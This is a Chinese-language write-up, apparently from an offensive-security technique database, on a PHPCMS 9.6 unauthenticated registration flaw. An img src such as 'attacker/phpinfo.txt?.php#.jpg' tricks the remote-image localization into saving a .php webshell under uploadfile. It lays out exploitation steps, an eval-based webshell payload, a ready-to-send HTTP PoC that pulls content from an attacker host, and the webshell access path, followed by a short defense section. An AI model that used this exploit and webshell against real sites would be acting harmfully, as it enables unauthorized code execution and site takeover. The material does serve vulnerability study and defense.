---
id: web-generic-file-upload-phpcms9-member-register-editor-remote-copy-php
title: 'PHPCMS 9.6 前台注册 editor 字段触发远程图片本地化：img src「xxx?.php#.jpg」骗过扩展名正则并被 # 截断，copy 落盘 .php webshell'
type: scenario
domain: web
path: web/generic/file-upload
technique: phpcms-member-register-editor-remote-copy-php-webshell
aliases:
- PHPCMS 9.6 任意文件上传
- PHPCMS 前台注册 webshell
- attachment download 远程本地化
- 'img src # 截断绕过'
- info[content] editor
- copy 远程文件写入 php
tags:
- php
- phpcms
- file-upload
- webshell
- path-extension-bypass
- remote-download
- cms
- source-audit
cve: []
severity: high
confidence: high
affected_versions: PHPCMS 9.6
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V786
  verified_at: '2026-11-14T22:42:24+08:00'
  notes: 已对照原文25图核对register->member_input->editor->attachment::download链；#截断与fileext取.php均与调试截图一致；修正：new_html_special_chars并不会被还原（截图显示value仍为实体编码，正则仍可匹配），原文只展示.php文件生成未展示访问执行（RCE解析依赖uploadfile配置），变体.php?.jpg无法让fileext得到php已删除；affected_versions按原文标题设为PHPCMS 9.6
---

## 一句话结论

PHPCMS 9.6 前台注册接口在开启模型选择时，会把 POST 的模型字段 `info[content]`（`v9_model_field` 中 formtype=editor）交给 `attachment::download()` 做「远程图片本地化」；该函数只用正则要求 URL 以 `gif|jpg|jpeg|bmp|png` 结尾，而 `http://attacker/phpinfo.txt?.php#.jpg` 既满足 `.jpg` 结尾、又在随后被 `#` 截断成 `http://attacker/phpinfo.txt?.php`，扩展名取 `.php` 后经 `copy()` 把攻击者服务器上的任意内容写入 `uploadfile/<日期>/<随机>.php`——前台匿名注册即可在 Web 目录落地可执行 PHP 文件（原文用 phpinfo.txt 作为远程内容并实测在 `uploadfile/2022/1231/` 生成 `.php`；未展示访问执行截图，实际 RCE 取决于 uploadfile 目录解析配置）。

## 原理

- **入口与字段分发**：`phpcms/modules/member/index.php` 的 `register()` 在 `$member_setting['choosemodel']` 开启时 `require member_input.class.php` 并调用 `$member_input->get($_POST['info'])`（`array_map('new_html_special_chars', $_POST['info'])` 只把 `<`/`>` 编码成实体，`src=` 后的 URL 文本仍原样保留，正则照样能匹配；调试截图显示 `get()`/`download()` 入口处 `$value` 仍是 `&lt;img src=...&gt;`）。`get()` 按 `v9_model_field` 里该字段的 `formtype` 做方法分发：`$func = $this->fields[$field]['formtype']; if (method_exists($this,$func)) $value = $this->$func($field,$value);`。POC 用 `modelid=11`，其 `content` 字段 formtype 为 `editor`。
- **远程本地化 sink**：`editor()` 调 `attachment::download($content, $value, $watermark)`。`download()`：
  1. `$string = new_stripslashes($value)`；
  2. `preg_match_all("/(href|src)=([\"']?)([^\"' ]+)\.(". $ext .")\2/i", $string, $matches)`，`$ext = 'gif|jpg|jpeg|bmp|png'`——**只校验 URL 字符串以这几种扩展名结尾**，不解析 URL 结构；
  3. 每个匹配过 `fillurl()`：`if ($pos = strpos($surl,'#')) $surl = substr($surl,0,$pos)`，**`#` 及其后被丢弃**；
  4. 遍历 URL：`$filename = fileext($file)`（取最后一个 `.` 后的字符串）→ `$filename = $this->getname($filename)` 生成本地随机名（如 `20221231115044183.php`），`$newfile = $uploaddir.$filename`，`$upload_func = 'copy'`，`copy($file, $newfile)` 把远程内容写到 `uploadfile/2022/1231/` 下。
- **为什么绕过成立**：URL 的 path 是 `/phpinfo.txt`、query 是 `.php`、fragment 是 `.jpg`。正则看到的是整串以 `.jpg` 结尾（fragment 部分），满足白名单；`#` 截断后远程请求变成 `http://attacker/phpinfo.txt?.php`（服务器忽略 query，返回 phpinfo.txt 的任意内容）；而本地落盘文件名取整串最后一个 `.` 之后——是 `.php`。三个解析层（扩展名白名单、fragment、文件名扩展名）对同一字符串的理解不一致，攻击者同时满足各自的检查又让危险值落到文件系统。
- **为什么不需要登录**：注册页对游客开放（`allowregister` 默认开启），`info[content]` 在注册时即被处理，文件在插入用户数据之前就已写入磁盘；原文后续 `v9_member_detail` 插入报错只是字段不匹配的副作用（可爆路径），与写入成功无关。
- **危害**：远程内容完全可控 + 落盘为 `.php` + uploadfile 目录默认可直接访问解析 → 前台未授权 getshell。

## 触发条件

- 目标为存在该实现的 PHPCMS 9.6 及其安装包版本；站点开放注册（`allowregister=1`）且开启模型选择（`choosemodel=1`，注册页默认带模型字段时即是）。
- 攻击者可架设远程 HTTP 服务（或用任意可控公网文件地址）提供 payload 内容，目标服务器能出网 `copy`。
- `uploadfile` 目录可写且 PHP 文件可被访问解析（默认配置）。

## 利用步骤

1. 在攻击者服务器放置内容为 webshell 的文件（如 `phpinfo.txt`/`<?php @eval($_POST['x']);?>` 的 txt）。
2. 向注册接口提交（原文 POC）：
   `POST /index.php?m=member&f=index&v=register&siteid=1&modelid=11&username=test2&password=test2123&email=test2@163.com&info[content]=<img src=http://attacker/phpinfo.txt?.php#.jpg>&dosubmit=1&protocol=`
3. 跟踪服务端流程，确认 `copy()` 在 `uploadfile/<y>/<m><d>/` 生成随机名 `.php` 文件（原文生成 `20221231115044183.php`）。
4. 访问 `http://target/uploadfile/2022/1231/20221231115044183.php` 执行（原文只展示该文件生成，未访问执行；能否解析取决于 uploadfile 配置，需自行验证）。
5. 若 uploadfile 受保护，结合目录列举/其他入口找实际路径；批量时可用同一接口反复写不同文件。

## PoC

```text
POST /index.php?m=member&f=index&v=register HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

siteid=1&modelid=11&username=test2&password=test2123&email=test2@163.com&info[content]=<img src=http://attacker/phpinfo.txt?.php#.jpg>&dosubmit=1&protocol=
```

服务端等价代码路径：

```php
// member/index.php
$_POST['info'] = array_map('new_html_special_chars', $_POST['info']);
$user_model_info = $member_input->get($_POST['info']);
// member_input.class.php -> editor()
$value = $this->attachment->download('content', $value, $watermark_enable);
// attachment.class.php -> download()
// 正则要求 URL 以 gif|jpg|jpeg|bmp|png 结尾；# 截断；fileext 取 .php；copy 落盘
```

## 变体与关联

- 变体：`modelid` 换成其他含 editor 字段的模型；`info[content]` 里可放多个 `<img>` 一次写多个文件；payload 内容也可以是 `<?php ... ?>` 的任意代码。
- 变体：`#` 后不一定是 `.jpg`，任何白名单扩展名（`#.png`）均可；关键是 `#` 截断后的 URL 最后一段必须是 `.php`（本例用 query `.php`），否则 `fileext` 仍会按最后扩展名落盘。
- 关联：[[web-generic-file-upload-baijiacms-fetch-net-file-upload-arbitrary-extension]]、[[web-generic-file-upload-ueditor-net-catchimage-source-remote-write-aspx]]、[[web-generic-file-upload-wordpress-wp-downloadmanager-addfile-no-extension-check]]（同属「远程抓取/本地化功能未校验最终落盘扩展名」类）；远程抓取同时是 SSRF 原语。
- 边界：依赖服务器出网；目标 uploadfile 目录若禁止脚本解析或不在 Web 根则降到任意文件写入；原文环境为 PHPCMS 9.6 安装包目录（`install_package`）。

## 检测与防御

- 远程本地化前用 `parse_url()` 解析并只取 path 判断扩展名，禁止 URL 含 `?`/`#` 等拼接字符绕过；下载后按白名单重新生成文件名与扩展名（不沿用 URL 扩展名）。
- `uploadfile` 目录配置为不解析 PHP（`php_flag engine off`/独立域名/对象存储），写入后统一走静态资源。
- 注册接口对 `info` 字段做类型白名单（editor 字段禁止含远程 URL 或强制本地化走审核）；限制服务器出网。
- 升级/替换停止维护的 PHPCMS；对 `attachment::download` 这类通用本地化函数做安全审计。
